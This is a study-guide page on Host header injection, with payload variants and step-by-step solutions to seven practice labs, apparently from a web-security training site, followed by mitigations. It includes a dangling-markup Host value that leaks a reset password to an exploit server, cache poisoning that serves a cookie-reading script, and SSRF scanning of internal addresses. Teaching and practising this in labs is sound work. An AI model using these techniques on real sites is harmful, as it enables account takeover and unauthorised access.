[Home](../README.md) / [All topics](README.md) / HTTP and caching

# Host header injection

> **In plain words:** The site believes a false name for itself.

Your browser tells the server, "I'm looking for example.com." Some servers simply believe whatever name they hear and repeat it. So we introduce ourselves with a false one.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [What to try](#what-to-try) · [Labs](#labs) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (7)</b></summary>

1. [Basic password reset poisoning](#lab-basic-password-reset-poisoning)
2. [Password reset poisoning with dangling markup](#lab-password-reset-poisoning-with-dangling-markup)
3. [Web cache poisoning via an ambiguous request](#lab-web-cache-poisoning-via-an-ambiguous-request)
4. [Host header authentication bypass](#lab-host-header-authentication-bypass)
5. [Routing-based SSRF](#lab-routing-based-ssrf)
6. [SSRF through flawed request parsing](#lab-ssrf-through-flawed-request-parsing)
7. [Connection state attack](#lab-connection-state-attack)

</details>

## So, what is it?

The `Host` header tells a server which website the browser wants. Problems start when the app trusts it without checking.

Some proxies choose the destination from this header, so a change may send the request elsewhere. Burp keeps the target and the header separate, which makes testing possible.

## Impact: why should you care?

One small lie, and many doors:

1. Web cache poisoning
2. Password reset poisoning
3. Access to other sites on the same server
4. Bypassed security controls
5. Open redirects or injected content
6. Business logic flaws
7. Server-side flaws such as SQL injection

## What to try

### Changed values

```http
Host: vulnerable-website.com:bad-stuff-here
Host: notvulnerable-website.com
Host: hacked-subdomain.vulnerable-website.com
```

### Two Host headers

```http
GET /example HTTP/1.1
Host: vulnerable-website.com
Host: bad-stuff-here
```

### Full address in the request line

```http
GET https://vulnerable-website.com/ HTTP/1.1
Host: bad-stuff-here
```

### An indented header

```http
GET /example HTTP/1.1
    Host: bad-stuff-here
Host: vulnerable-website.com
```

### Other headers

Proxies use extra headers to pass on the original host. Try these:

- `X-Forwarded-Host`
- `X-Host`
- `X-Forwarded-Server`
- `X-HTTP-Host-Override`
- `Forwarded`

## Labs

We start with a password reset email that goes to the wrong person.

### Lab: Basic password reset poisoning

**Your goal:** Log in as `carlos`.

**The method:** The reset email builds its link from the `Host` header, so the token goes to the server you name.

**Let's do it, step by step**

1. Send `POST /forgot-password` to Repeater.
2. Change `Host` to your exploit server and the username to `carlos`.
3. Send it and copy the token from the exploit server's log.
4. Open your own reset link, replace the token and set a new password.
5. Log in as `carlos`.

If `Host` is protected, try `X-Forwarded-Host`, as on the [Authentication](04-authentication.md) page.

### Lab: Password reset poisoning with dangling markup

**Your goal:** Log in as `carlos`.

**The method:** The email contains the new password. An unfinished link swallows it and sends it to you.

**Let's do it, step by step**

1. Add a port to the `Host` header, such as `:80`. The site accepts any text there.
2. View the raw email. Your text appears inside a link.
3. Change the username to `carlos` and break out of the link:

```http
Host: YOUR-LAB-ID.web-security-academy.net:'<a href="//YOUR-EXPLOIT-SERVER.exploit-server.net/?
```

4. Open the log. The text after `/?` contains the new password.
5. Log in as `carlos`.

### Lab: Web cache poisoning via an ambiguous request

**Your goal:** Show the cookie of everyone who opens the home page.

**The method:** The cache reads the first `Host` header, but the page uses the second one for a script address.

**Let's do it, step by step**

1. Add `?cb=123` to the request, so you don't affect others while testing.
2. Add a second `Host` header. Its value appears in the address of `/resources/js/tracking.js`.
3. On the exploit server, create `/resources/js/tracking.js` with `alert(document.cookie)`.
4. Put the exploit server's name in the second header.
5. Remove `?cb=123` and send the request until it is cached.

### Lab: Host header authentication bypass

**Your goal:** Delete `carlos`.

**The method:** The admin panel is only for "local" users, and the server decides that from the header.

**Let's do it, step by step**

1. Open `/admin`. It says that only local users have access.
2. Change `Host` to `localhost`. The panel opens.
3. Send `GET /admin/delete?username=carlos` with the same header.

### Lab: Routing-based SSRF

**Your goal:** Reach an internal admin panel and delete `carlos`.

**The method:** A front-end server sends the request to whichever address `Host` contains.

**Let's do it, step by step**

1. Put your Collaborator address in `Host`. A request arrives, so the server follows it.
2. In Intruder, turn off **Update Host header to match target**.
3. Set `Host` to `192.168.0.§0§` and test 0 to 255. A `302` reply shows the admin panel.
4. Open `/admin` with that address. Copy the CSRF token and the new session cookie.
5. Delete the user:

```text
GET /admin/delete?csrf=YOUR-TOKEN&username=carlos
```

### Lab: SSRF through flawed request parsing

**Your goal:** The same as in the previous lab.

**The method:** `Host` is checked, but not when the request line contains the full address.

**Let's do it, step by step**

1. Write the request line with the full lab address:

```http
GET https://YOUR-LAB-ID.web-security-academy.net/ HTTP/1.1
Host: YOUR-COLLABORATOR
```

2. Poll **Collaborator**. The changed `Host` is used.
3. Continue as in the previous lab, keeping the full address in the request line.

### Lab: Connection state attack

**Your goal:** Reach the admin panel at `192.168.0.1` and delete `carlos`.

**The method:** The server checks only the first request on a connection and trusts the rest.

**Let's do it, step by step**

1. Make two tabs: a normal `GET /` request, and `GET /admin` with `Host: 192.168.0.1`.
2. Put them in a group and set `Connection: keep-alive`.
3. Choose **Send group in sequence (single connection)**.
4. The second reply is the admin panel. Copy the CSRF token.
5. Change the second request to a `POST` to `/admin/delete` with the token and `username=carlos`. Send the group again.

## Mitigation: how do we fix it?

Teach the server its own name, so nobody else has to tell it:

- Set the site's own domain in the configuration instead of reading it from the header.
- If you must read it, compare it with a list of allowed domains.
- Don't support extra headers such as `X-Forwarded-Host` unless you need them.
- Configure the load balancer to forward requests only to known addresses.
- Don't host internal sites on the same server as public ones.

---

### Before you go

You've introduced yourself as somebody else seven times. Take a breath, because the next page is the hardest one here.

Previous: [Buffer overflow](34-buffer-overflow.md) | Next: [HTTP request smuggling](36-request-smuggling.md)
